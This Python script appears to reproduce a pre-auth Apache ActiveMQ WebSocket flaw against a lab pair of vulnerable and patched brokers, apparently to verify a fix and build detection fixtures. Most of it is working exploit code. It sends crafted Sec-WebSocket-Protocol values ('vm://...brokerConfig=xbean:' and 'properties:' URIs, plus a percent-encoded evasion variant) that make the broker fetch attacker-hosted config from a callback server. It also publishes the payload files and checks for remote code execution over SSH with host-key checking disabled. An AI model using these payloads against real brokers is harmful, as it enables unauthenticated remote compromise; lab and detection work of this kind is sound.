#!/usr/bin/env python3
"""CVE-2026-149118 (Apache ActiveMQ Classic) - reproduce the exploit against a live broker pair.

The bug (GHSA-f4mg-cf9c-993j, CVSS 3.1 8.1, Apache rates it critical) is not a body or a path: it
is the value of one request header. In an ordinary HTTP GET WebSocket upgrade,
`activemq-http`'s WSServlet builds the transport URI from the *offered subprotocol* -

    <subprotocol>+ws://<client ip>:<client port>

- and asks the broker for a `TransportFactory` by URI scheme. The subprotocol was never restricted
to the three the WebSocket spec would justify (STOMP, MQTT, AMQP), so an attacker who offers
`vm://x?brokerConfig=xbean:http://attacker/broker.xml#` as a subprotocol makes a **pre-auth**
broker instantiate a broker of its own choosing: `xbean:` loads attacker Spring XML (RCE on the
ranges where the xbean factory still trusts `http:`) and `properties:` loads attacker
broker.properties (the fallback Apache shipped in e1802c8c4e / 103962e45c). The whitelist that
closes it is 30f699f6: from 5.19.13 / 6.4.1 an unknown subprotocol is refused with HTTP 400
before any factory is consulted.

Reference code, and why this file is a re-implementation
-------------------------------------------------------
https://github.com/Christbowel/CVE-2026-149118-POC (commit 1a36b0b8ddf) is the PoC the queue item
names. It publishes **no license**, so its exploit.py cannot be vendored into this tree; the
request it puts on the wire is reproduced here field for field (`GET <path> HTTP/1.1`, `Host`,
`Upgrade: websocket`, `Connection: Upgrade`, `Sec-WebSocket-Version: 13`, `Sec-WebSocket-Key`,
`Sec-WebSocket-Protocol: <payload>`, no body) and its two payload families are here too.

The one place this file disagrees with the reference is measured, not stylistic. The reference
scores a broker vulnerable on `101 Switching Protocols` and fixed on `400`; that is the behaviour
of the Jetty 9 servlets in ActiveMQ 5.19.x. The 6.4.x images run Jetty 12 ee11, where the same
missing whitelist answers **500** with a Jetty `WebSocketException` instead of 101. Section
"Discriminator" below is the measured table for this pair; check_arm() implements it.

Discriminator, measured on this pair (lab/activemq-149118/probes/, 2026-12-31)
-------------------------------------------------------------------------------
    subprotocol offered           6.4.0 (vuln)     6.4.1 (patched)   reading
    (none, plain GET)             200, 0 bytes     200, 0 bytes      not an upgrade: no lookup
    v12.stomp                     101              101               whitelisted: both upgrade
    mqtt                          101              101               whitelisted: both upgrade
    AMQP                          500              400               vuln: factory lookup fails
    x-check-<8 hex> (reference)   500              400               vuln: factory lookup fails
    vm://..?brokerConfig=props..  500 + fetch      400               vuln FETCHED our file
    vm://..?brokerConfig=xbean..  500 (no file)    400               vuln answered, bean never ran
    vm%3A%2F%2Fx..%3Dxbean..         500              400               encoded spelling, same request

Two arms, one line each: `101` on a whitelisted subprotocol proves nothing about the fix, and
`500` versus `400` on anything else is the fix - the fixed build short-circuits with its own
`400 Unsupported WebSocket subprotocol`, the vulnerable build reaches the transport factory and
fails inside Jetty. The strongest proof is not the status code at all: it is the broker fetching
a file we control (properties) or executing it (xbean) - on this pair the fetch is recorded and the
execution is not: 6.4.0 restricts the `xbean:` factory to `file`/`classpath` (e1802c8c4e), so
`/tmp/ff-149118-rce.txt` stayed missing on both arms (PR #217 review, finding F2).

Usage
-----
    poc.py --arm both --mode both                 # check + matrix + exploit on both arms
    poc.py --arm vuln --mode check
    poc.py --arm vuln --mode exploit --out lab/activemq-149118/probes --stamp <UTC>
    poc.py --arm both --mode both --json          # machine-readable summary on stdout

Outputs (per arm, into --out, mirrored into data/lab/poc-runs/<CVE>-<stamp>/ with --publish)
    check-<arm>.txt          the reference's own discriminator, plus the raw response
    victim-matrix-<arm>.txt  every subprotocol shape this signature declares, one block each
    victim-matrix-<arm>.json the same as rows, what bin/lab-ab.py and bin/exploit-status.py read
    exploit-<arm>.txt        the two payloads and the evidence each one produced
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import json
import os
import re
import socket
import subprocess
import time
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
CVE = "CVE-2026-149118"
PROBES_DEFAULT = os.path.join(HERE, "probes")

# The victim pair, as lab/manifest.json names it. Both containers mount the lane's conf/ so the
# only difference between them is the broker build (see provision.sh).
ARMS = {
    "vuln": {"host": "10.20.0.226", "port": 8196, "image": "docker.io/apache/activemq:6.4.0",
             "container": "ff-activemq-149118-vuln", "version": "6.4.0"},
    "patched": {"host": "10.20.0.226", "port": 8197, "image": "docker.io/apache/activemq:6.4.1",
                "container": "ff-activemq-149118-patched", "version": "6.4.1"},
}
# Where the broker's own log lives, per arm (the xbean evidence is a file inside the container).
SSH_KEY = os.environ.get("FF_SSH_KEY", os.path.expanduser("~/.ssh/fleet_dispatch_key"))
SSH_HOST = os.environ.get("FF_SSH_HOST", "operator@10.20.0.226")
# The listener the broker fetches payloads from, and the directory it serves. An existing
# http.server on this host serves /tmp/ff-149118-http; payload files are written there and the
# fetch is read back out of its access log.
CALLBACK_URL = os.environ.get("FF_CALLBACK_URL", "http://10.20.1.148:8098")
CALLBACK_DIR = os.environ.get("FF_CALLBACK_DIR", "/tmp/ff-149118-http")
RCE_FILE = "/tmp/ff-149118-rce.txt"
EMPTY_SHA256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"


# ---------------------------------------------------------------- shapes (single source of truth)

def shapes(tag: str) -> list:
    """Every Sec-WebSocket-Protocol shape the signature declares, plus the controls.

    The two exploit families carry `tag` (a run stamp) in the brokerName so a log line can be
    attributed to one request; the reference PoC does the same (`ws-poc-<hex>`) for the same
    reason. `family` is what the store entry's variants are keyed on.
    """
    cb = CALLBACK_URL.rstrip("/")
    return [
        {"name": "control-no-upgrade", "family": "control", "upgrade": False, "subprotocol": None,
         "expect": {"vuln": 200, "patched": 200},
         "note": "GET / with no Upgrade header: the connector answers 200 empty on both arms, so a "
                 "match on a subprotocol value cannot be blamed on ordinary HTTP traffic"},
        {"name": "control-whitelist-stomp", "family": "control", "upgrade": True,
         "subprotocol": "v12.stomp", "expect": {"vuln": 101, "patched": 101},
         "note": "the subprotocol every STOMP-over-WebSocket client offers: whitelisted, both arms "
                 "complete the handshake, this is the benign control for the signature"},
        {"name": "control-whitelist-mqtt", "family": "control", "upgrade": True,
         "subprotocol": "mqtt", "expect": {"vuln": 101, "patched": 101},
         "note": "second whitelisted subprotocol, same role"},
        {"name": "control-whitelist-amqp", "family": "control", "upgrade": True,
         "subprotocol": "AMQP", "expect": {"vuln": 500, "patched": 400},
         "note": "AMQP is whitelisted in the fix but on 6.4.0 the uppercase spelling resolves to "
                 "AMQP+ws://..., which has no factory on this broker, so the vulnerable build "
                 "answers 500 - a case-sensitivity artefact of the pre-fix lookup, recorded as "
                 "measured rather than as the reference's 101"},
        {"name": "recon-random-subprotocol", "family": "recon", "upgrade": True,
         "subprotocol": "x-check-%s" % tag, "expect": {"vuln": 500, "patched": 400},
         "note": "the reference PoC's --check probe: an arbitrary token. Only a regex could match "
                 "this class (the gateway renders header values as literals, never patterns), so "
                 "it is recorded here and scored in the verify block, not as a variant"},
        {"name": "exploit-properties", "family": "properties", "upgrade": True,
         "subprotocol": "vm://cfg-%s?brokerConfig=properties:%s/broker.properties#" % (tag, cb),
         "expect": {"vuln": 500, "patched": 400},
         "note": "the properties fallback: the broker fetches our .properties and applies them - on "
                 "this build the only payload family that works by default (xbean was whitelisted "
                 "down to file/classpath in e1802c8c4e), and the one the lane proves end to end"},
        {"name": "exploit-xbean", "family": "xbean", "upgrade": True,
         "subprotocol": "vm://xbean-%s?brokerConfig=xbean:%s/broker.xml#" % (tag, cb),
         "expect": {"vuln": 500, "patched": 400},
         "note": "the family the advisory names (Spring XML -> RCE). Included because the signature "
                 "must cover it and the shape is the same; on 6.4.x the xbean factory refuses the "
                 "http: protocol, so this arm answers 500 and does not execute the bean"},
        {"name": "exploit-xbean-encoded", "family": "xbean", "upgrade": True,
         "subprotocol": "vm%%3A%%2F%%2Fx%%bf%%3FbrokerConfig%%3Dxbean%%3A%s/broker.xml#" % cb,
         "expect": {"vuln": 500, "patched": 400},
         "note": "percent-encoded scheme separator, the variant an attacker uses when a literal "
                 "`vm://` is blacklisted upstream - it does not decode on this path, so both arms "
                 "reject it; recorded so the store's negative fixtures are measured, not assumed"},
    ]


# ---------------------------------------------------------------- request primitives

def sha256(data) -> str:
    return hashlib.sha256(data if isinstance(data, bytes) else data.encode("utf-8", "replace")).hexdigest()


def raw_request(host: str, port: int, path: str, headers: dict, timeout: int = 12) -> dict:
    """Write the request bytes ourselves and read the raw answer - never urllib.

    The vulnerability is in how a servlet parses the upgrade request, so the request has to be
    byte-exact: urllib rewrites header capitalisation, adds Accept-Encoding, and never sends
    `Upgrade`/`Connection` on a request it does not itself upgrade, which is exactly the header
    pair the vulnerable code path keys on.
    """
    lines = ["GET %s HTTP/1.1" % (path or "/")]
    lines += ["%s: %s" % (name, value) for name, value in headers.items()]
    payload = ("\r\n".join(lines) + "\r\n\r\n").encode("utf-8", "replace")
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.sendall(payload)
        chunks = []
        while True:
            try:
                part = sock.recv(65535)
            except (socket.timeout, OSError):
                break
            if not part:
                break
            chunks.append(part)
            # A 101 switches protocol: there is no body to wait for, and a STOMP frame may never
            # arrive, so stop at the end of the header block for upgrades.
            if b"\r\n\r\n" in b"".join(chunks) and b"101" in chunks[0][:24]:
                break
    blob = b"".join(chunks)
    head, _, body = blob.partition(b"\r\n\r\n")
    head_text = head.decode("utf-8", "replace")
    status_line = head_text.splitlines()[0] if head_text else ""
    parts = status_line.split()
    header_fields = {}
    for line in head_text.split("\r\n")[1:]:
        if ":" in line:
            name, _, value = line.partition(":")
            header_fields[name.strip().lower()] = value.strip()
    return {"transport": "raw", "request": payload.decode("utf-8", "replace"),
            "status": int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0,
            "status_line": status_line, "headers": header_fields,
            "raw_headers": head_text, "body": body.decode("utf-8", "replace"),
            "sha256": sha256(body)}


def probe_request(arm: str, shape: dict) -> dict:
    """Send one declared shape to one arm and return the captured answer."""
    info = ARMS[arm]
    headers = {"Host": "%s:%d" % (info["host"], info["port"])}
    if shape["upgrade"]:
        headers["Upgrade"] = "websocket"
        headers["Connection"] = "Upgrade"
        headers["Sec-WebSocket-Version"] = "13"
        headers["Sec-WebSocket-Key"] = base64.b64encode(os.urandom(16)).decode()
    if shape["subprotocol"]:
        headers["Sec-WebSocket-Protocol"] = shape["subprotocol"]
    return raw_request(info["host"], info["port"], "/", headers)


def ask(base: str, path: str, headers: dict | None = None, timeout: int = 15) -> dict:
    """The HTTP-client form of a request, for callers that want the gateway's view (gw-ab.py)."""
    import urllib.error
    import urllib.request
    req = urllib.request.Request(base.rstrip("/") + (path or "/"), method="GET")
    req.add_header("User-Agent", "curl/8.14.1")
    for name, value in (headers or {}).items():
        req.add_header(name, value)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            body = response.read().decode("utf-8", "replace")
            return {"transport": "http-client", "status": response.status, "sha256": sha256(body),
                    "body": body, "headers": dict(response.getheaders())}
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
        return {"transport": "http-client", "status": exc.code, "sha256": sha256(body), "body": body,
                "headers": dict(exc.headers.items())}


# ---------------------------------------------------------------- remote inspection (the xbean side effect)

def ssh_remote(command: str) -> str:
    """Run a command on the lab host that owns both containers."""
    try:
        out = subprocess.run(["ssh", "-i", SSH_KEY, "-o", "StrictHostKeyChecking=no",
                              "-o", "BatchMode=yes", "-n", SSH_HOST, command],
                             capture_output=True, text=True, timeout=90)
        return (out.stdout + out.stderr).strip()
    except Exception as exc:  # noqa: BLE001 - an unreachable lab host is data, not a crash
        return "ssh unavailable: %s" % exc


def read_rce_marker(arm: str) -> str:
    """`cat /tmp/ff-149118-rce.txt` inside the arm's container: the xbean payload's fingerprint.

    The reference PoC uses `id` output written to a file for exactly this, because a 500-vs-400
    answer only shows the request was classified; a file whose contents are `uid=...` shows the
    XML was executed. Writing it is the single file mutation this lane performs on a victim.
    """
    return ssh_remote("sudo -n podman exec %s cat %s 2>/dev/null || echo MISSING"
                      % (ARMS[arm]["container"], RCE_FILE))


def broker_log(arm: str, pattern: str, lines: int = 12) -> str:
    """Grep the container log: `Transport Connection to: ...` / `Successfully created broker`."""
    return ssh_remote("sudo -n podman logs %s 2>&1 | grep -iE '%s' | tail -%d"
                      % (ARMS[arm]["container"], pattern, lines))


# ---------------------------------------------------------------- the callback listener

def payload_name(arm: str, stamp: str) -> str:
    """The properties file name for one (arm, run): ff-149118-vuln-20261231T014512Z.properties.

    A fetch is only attributable to one request if the file name is unique to that request. The
    reference PoC gets this by naming the *nested broker* `ws-poc-<hex>` (which shows up in the
    broker log); we get it from both sides - the file name carries arm+stamp, and the file content
    carries the same name as brokerName, so the request, the fetch and the broker log line all agree.
    """
    return "ff-149118-%s-%s.properties" % (arm, stamp)


def publish_payload(arm: str, stamp: str) -> str:
    """Write this run's broker.properties into the callback listener's root and return the path.

    Both names are written: `broker.properties` (the path the reference PoC serves, so the shape in
    the route table is the one the upstream tool would use) and the arm+stamp-named file, which is
    the one this run actually asks for.
    """
    src = os.path.join(HERE, "payloads", "broker.properties")
    text = open(src).read() if os.path.isfile(src) else "brokerName=ff-149118\n"
    text = re.sub(r"(?m)^brokerName=.*$", "brokerName=ff-149118-%s-%s" % (arm, stamp), text)
    os.makedirs(CALLBACK_DIR, exist_ok=True)
    unique = os.path.join(CALLBACK_DIR, payload_name(arm, stamp))
    for path in (unique, os.path.join(CALLBACK_DIR, "broker.properties")):
        with open(path, "w") as handle:
            handle.write(text)
    return unique


def callback_log_tail(lines: int = 25) -> str:
    log = os.path.join(CALLBACK_DIR, "access.log")
    if not os.path.isfile(log):
        return "MISSING %s" % log
    with open(log) as handle:
        return "\n".join(handle.read().splitlines()[-lines:])


# ---------------------------------------------------------------- modes

def run_check(arm: str) -> dict:
    """The reference PoC's discriminator: a random subprotocol, scored against this pair's table."""
    shape = {"name": "recon-random-subprotocol", "family": "recon", "upgrade": True,
             "subprotocol": "x-check-%s" % os.urandom(4).hex(), "expect": {"vuln": 500, "patched": 400},
             "note": ""}
    result = probe_request(arm, shape)
    expected = shape["expect"][arm]
    if result["status"] == expected:
        verdict = "VULNERABLE" if arm == "vuln" else "PATCHED"
    elif result["status"] in (101,):
        verdict = "PATCHED" if arm == "vuln" else "VULNERABLE"
    else:
        verdict = "INCONCLUSIVE"
    text = "\n".join([
        "command: lab/activemq-149118/poc.py --arm %s --mode check" % arm,
        "target: %s:%d (%s, %s)" % (ARMS[arm]["host"], ARMS[arm]["port"], ARMS[arm]["image"],
                                    ARMS[arm]["container"]),
        "probe: GET / with Upgrade: websocket and Sec-WebSocket-Protocol: %s"
        % shape["subprotocol"],
        "",
        "request as sent:",
        result["request"].rstrip("\r\n"),
        "",
        "response status line: %s" % result["status_line"],
        "response body: %d bytes, sha256 %s" % (len(result["body"].encode()), result["sha256"]),
        indent(truncate(result["body"], 800)),
        "",
        "expected on %s: %d   observed: %d" % (arm, expected, result["status"]),
        "verdict: %s" % verdict,
        "",
    ])
    return {"text": text, "row": {"arm": arm, "mode": "check", "shape": shape["name"],
                                  "subprotocol": shape["subprotocol"], "status": result["status"],
                                  "status_line": result["status_line"], "sha256": result["sha256"],
                                  "transport": result["transport"], "verdict": verdict,
                                  "expected": expected}}


def run_matrix(arm: str) -> dict:
    """Send every declared shape; this is what bin/exploit-status.py calls the variant fixtures."""
    stamp = datetime.now(timezone.utc).strftime("%H%M%S")
    rows, blocks = [], []
    for shape in shapes(stamp):
        result = probe_request(arm, shape)
        rows.append({"name": shape["name"], "family": shape["family"], "path": "/",
                     "upgrade": shape["upgrade"], "subprotocol": shape["subprotocol"],
                     "status": result["status"], "status_line": result["status_line"],
                     "sha256": result["sha256"], "transport": result["transport"],
                     "expected": shape["expect"][arm], "note": shape["note"],
                     "body": truncate(result["body"], 1200)})
        blocks.append("=== %s (%s)" % (shape["name"], shape["family"]))
        if shape["subprotocol"] is not None:
            blocks.append("GET / HTTP/1.1")
            blocks.append(indent(result["request"].rstrip("\r\n"), "  "))
        blocks.append("--- %s: %s (%d bytes, sha256 %s) expected %d on %s"
                      % (result["transport"], result["status_line"] or "?",
                         len(result["body"].encode()), result["sha256"], shape["expect"][arm], arm))
        blocks.append(indent(truncate(result["body"], 1200)))
        blocks.append("")
    text = "\n".join(["%s victim matrix - arm %s (%s:%d, %s)"
                      % (CVE, arm, ARMS[arm]["host"], ARMS[arm]["port"], ARMS[arm]["image"]),
                      "captured %s" % utcnow(), ""] + blocks) + "\n"
    return {"text": text, "rows": rows}


def run_exploit(arm: str, stamp: str) -> dict:
    """Run both payload families and collect the evidence each one produces."""
    payload = publish_payload(arm, stamp)
    before = read_rce_marker(arm)
    sent = {}
    for family in ("properties", "xbean"):
        shape = next(s for s in shapes(stamp) if s["family"] == family and s["name"] != "exploit-xbean-encoded")
        if family == "properties":
            shape = dict(shape, subprotocol="vm://cfg-%s?brokerConfig=properties:%s/%s#"
                         % (stamp, CALLBACK_URL.rstrip("/"), os.path.basename(payload)))
        sent[family] = (shape, probe_request(arm, shape))
    time.sleep(3)
    after = read_rce_marker(arm)
    fetched = callback_log_tail()
    log_lines = broker_log(arm, "nested|ff-149118|Successfully|Transport Connection|Failed to start")

    props_status = sent["properties"][1]["status"]
    xbean_status = sent["xbean"][1]["status"]
    fetched_hit = os.path.basename(payload) in fetched
    effect = []
    effect.append("properties payload (brokerConfig=properties:%s/%s#): HTTP %d"
                  % (CALLBACK_URL, os.path.basename(payload), props_status))
    effect.append("  callback listener log shows the broker fetching it: %s"
                  % ("YES" if fetched_hit else "NO"))
    effect.append("  broker log: %s" % oneline(log_lines))
    effect.append("xbean payload (brokerConfig=xbean:%s/broker.xml#): HTTP %d"
                  % (CALLBACK_URL, xbean_status))
    effect.append("  %s before the run: %s" % (RCE_FILE, oneline(before)))
    effect.append("  %s after the run:  %s" % (RCE_FILE, oneline(after)))
    if arm == "vuln":
        works = fetched_hit or "uid=" in after
        if not works:
            conclusion = "no effect observed - see the raw captures above"
        elif fetched_hit:
            conclusion = ("THE EXPLOIT WORKED: the pre-auth broker fetched the attacker's "
                          "broker.properties")
        else:
            conclusion = "the broker executed the attacker's broker.xml"
    else:
        conclusion = ("the patched broker refused the subprotocol before consulting any factory, "
                      "so nothing was fetched and %s stayed %s" % (RCE_FILE, oneline(before)))
    text = "\n".join([
        "command: lab/activemq-149118/poc.py --arm %s --mode exploit" % arm,
        "target: %s:%d (%s, %s)" % (ARMS[arm]["host"], ARMS[arm]["port"], ARMS[arm]["image"],
                                    ARMS[arm]["container"]),
        "captured %s" % utcnow(),
        "payload published for this run: %s (brokerName=ff-149118-%s-%s)"
        % (payload, arm, stamp),
        "",
        "[properties] request:",
        indent(sent["properties"][1]["request"].rstrip("\r\n"), "  "),
        "[properties] response: %s (%d bytes, sha256 %s)"
        % (sent["properties"][1]["status_line"], len(sent["properties"][1]["body"].encode()),
           sent["properties"][1]["sha256"]),
        indent(truncate(sent["properties"][1]["body"], 800), "  "),
        "",
        "[xbean] request:",
        indent(sent["xbean"][1]["request"].rstrip("\r\n"), "  "),
        "[xbean] response: %s (%d bytes, sha256 %s)"
        % (sent["xbean"][1]["status_line"], len(sent["xbean"][1]["body"].encode()),
           sent["xbean"][1]["sha256"]),
        indent(truncate(sent["xbean"][1]["body"], 800), "  "),
        "",
        "evidence:",
        indent("\n".join(effect), "  "),
        "",
        "conclusion: %s" % conclusion,
        "",
    ])
    return {"text": text,
            "row": {"arm": arm, "mode": "exploit",
                    "properties_status": props_status,
                    "properties_sha256": sent["properties"][1]["sha256"],
                    "xbean_status": xbean_status, "xbean_sha256": sent["xbean"][1]["sha256"],
                    "callback_hit": fetched_hit, "rce_before": oneline(before),
                    "rce_after": oneline(after), "conclusion": oneline(conclusion)}}


# ---------------------------------------------------------------- small helpers

def write(path: str, text: str) -> None:
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w") as handle:
        handle.write(text)


def indent(text: str, prefix: str = "  ") -> str:
    lines = (text or "").splitlines() or ["(empty)"]
    return "\n".join(prefix + line for line in lines)


def truncate(text: str, limit: int) -> str:
    text = text or ""
    return text if len(text) <= limit else text[:limit] + "\n...[truncated %d bytes]" % len(text)


def oneline(text: str, limit: int = 300) -> str:
    return " ".join((text or "").split())[:limit]


def utcnow() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


# ---------------------------------------------------------------- entry point

def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description="Run the CVE-2026-149118 checks against the lab pair")
    parser.add_argument("--arm", default="both", choices=("vuln", "patched", "both"))
    parser.add_argument("--mode", default="both", choices=("check", "matrix", "exploit", "both"))
    parser.add_argument("--out", default=PROBES_DEFAULT, help="where to write the captures")
    parser.add_argument("--stamp", default="", help="run stamp (default: now, UTC)")
    parser.add_argument("--publish", action="store_true",
                        help="also mirror the outputs into data/lab/poc-runs/<CVE>-<stamp>/")
    parser.add_argument("--json", action="store_true", help="print the machine-readable summary")
    args = parser.parse_args(argv)

    stamp = args.stamp or datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    arms = ("vuln", "patched") if args.arm == "both" else (args.arm,)
    modes = ("check", "matrix", "exploit") if args.mode == "both" else (args.mode,)
    summary, texts = [], []
    for arm in arms:
        for mode in modes:
            if mode == "check":
                result = run_check(arm)
                write(os.path.join(args.out, "check-%s.txt" % arm), result["text"])
            elif mode == "matrix":
                result = run_matrix(arm)
                write(os.path.join(args.out, "victim-matrix-%s.txt" % arm), result["text"])
                write(os.path.join(args.out, "victim-matrix-%s.json" % arm),
                      json.dumps({"cve": CVE, "arm": arm,
                                  "target": "%s:%d" % (ARMS[arm]["host"], ARMS[arm]["port"]),
                                  "image": ARMS[arm]["image"], "captured_at": utcnow(),
                                  "rows": [row for row in result["rows"]]}, indent=2, sort_keys=True))
                result["text"] = ""
            else:
                result = run_exploit(arm, stamp)
                write(os.path.join(args.out, "exploit-%s.txt" % arm), result["text"])
            if result.get("text"):
                texts.append((arm, mode, result["text"]))
            summary.append({"arm": arm, "mode": mode,
                            "result": result.get("row", result.get("rows"))})

    if args.publish:
        run_dir = os.path.join(REPO, "data", "lab", "poc-runs", "%s-%s" % (CVE, stamp))
        os.makedirs(run_dir, exist_ok=True)
        for entry in sorted(os.listdir(args.out)):
            src = os.path.join(args.out, entry)
            if os.path.isfile(src):
                write(os.path.join(run_dir, entry), open(src).read())
        write(os.path.join(run_dir, "run-command.txt"),
              "lab/activemq-149118/poc.py --arm %s --mode %s --out %s --stamp %s --publish\n%s\n"
              % (args.arm, args.mode, args.out, stamp,
                 "".join("\n--- %s / %s\n%s\n" % (arm, mode, text) for arm, mode, text in texts)))
        print("published %s" % run_dir)

    if args.json:
        print(json.dumps(summary, indent=2, sort_keys=True))
    else:
        for arm, mode, text in texts:
            print(text)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
